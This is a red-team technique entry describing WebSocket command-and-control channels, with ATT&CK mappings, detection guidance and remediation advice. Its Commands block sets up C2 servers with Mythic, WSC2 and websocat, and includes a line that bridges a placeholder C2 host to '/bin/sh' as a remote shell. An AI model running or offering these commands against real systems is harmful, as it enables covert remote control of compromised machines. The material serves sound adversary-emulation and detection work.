---
id: COMM-WEBSOCKET-C2-CHANNEL
title: "WebSocket C2 Channel"
category: command-and-control
attack: ["T1071.001", "T1573.002", "T1572"]
platforms: ["windows", "linux", "web"]
tags: ["websocket", "wss", "web-protocols", "full-duplex", "tunneling"]
tools: ["mythic", "wsc2", "websocat", "wscat"]
risk: medium
---
# WebSocket C2 Channel

> **ATT&CK:** T1071.001, T1573.002, T1572 · **Category:** Command & Control · **Platforms:** windows, linux, web · **OPSEC risk:** medium

## Overview

WebSocket C2 upgrades an ordinary HTTP(S) request into a persistent, full-duplex WebSocket connection (ws:// or, over TLS, wss://) and runs the beacon over it. Unlike request/response HTTP beaconing, a single long-lived socket carries interactive, low-latency tasking in both directions, and because the handshake is standard HTTP on 80/443 it passes most proxies and blends with modern web apps that legitimately use WebSockets. Operators front it with a reverse proxy/CDN and valid TLS so the channel resembles normal real-time web traffic.

## Commands

```bash
# Mythic: install the WebSocket C2 profile, then start it and build an agent (e.g. Apollo/Poseidon) configured for the ws(s) endpoint.
sudo ./mythic-cli install github https://github.com/MythicC2Profiles/websocket
# Validate the listener by opening a client WebSocket to the C2 endpoint and confirming the 101 upgrade and bidirectional message flow.
wscat -c wss://<C2_HOST>:<PORT>/<PATH>
# WSC2: launch the WebSocket C2 server, which serves JS/HTA stagers and manages agents over the ws channel.
git clone https://github.com/Arno0x/WSC2 && python2 wsc2.py
# websocat: stand up a raw WebSocket listener on the redirector/C2 to accept the implant's socket.
websocat -s 0.0.0.0:<PORT>
# websocat: on the target (CTF/lab demo), bridge an outbound WebSocket to a local shell to give the operator an interactive full-duplex channel.
websocat wss://<C2_HOST>/<PATH> cmd:/bin/sh
```

## Detection & OPSEC

the WebSocket upgrade is a visible fingerprint even under TLS at the metadata layer: the initial request carries Upgrade: websocket, Connection: Upgrade and a Sec-WebSocket-Key header, and the server answers HTTP 101 Switching Protocols. Proxies and Zeek http.log record the 101 and destination; a 101 to a newly-registered, uncategorized or rare domain is a strong lead. After the upgrade the flow becomes a single long-lived connection with no further HTTP transactions, producing unusual duration and byte-count profiles that beacon/flow analytics (RITA, NDR, NetFlow) flag versus normal browsing. TLS hides the payload, so lean on SNI, certificate anomalies and JA3/JA3S fingerprints, and on the host correlate the socket to its process via Sysmon Event ID 3 / EDR: a non-browser process holding a persistent wss connection to one host is anomalous. Noise level: medium — the handshake and persistence are detectable, but it hides well amid legitimate WebSocket apps.

## Remediation

Force outbound web traffic through an inspecting forward proxy that terminates TLS and examines the Upgrade handshake; block or hold WebSocket upgrades to uncategorized and newly-registered domains, and allowlist the few destinations from server segments that legitimately need WebSockets. Deny direct outbound 80/443 so nothing bypasses the proxy. Alert on HTTP 101 responses from rare destinations and on long-lived, low-variance flows in proxy/NetFlow/NDR analytics, and use EDR to attribute persistent wss connections to the originating process. Keep destination categorization and threat-intel feeds current, and treat a non-browser process maintaining a WebSocket to a single uncategorized host as an incident.

## References

- https://attack.mitre.org/techniques/T1071/001/
- https://attack.mitre.org/techniques/T1573/002/
- https://docs.mythic-c2.net/

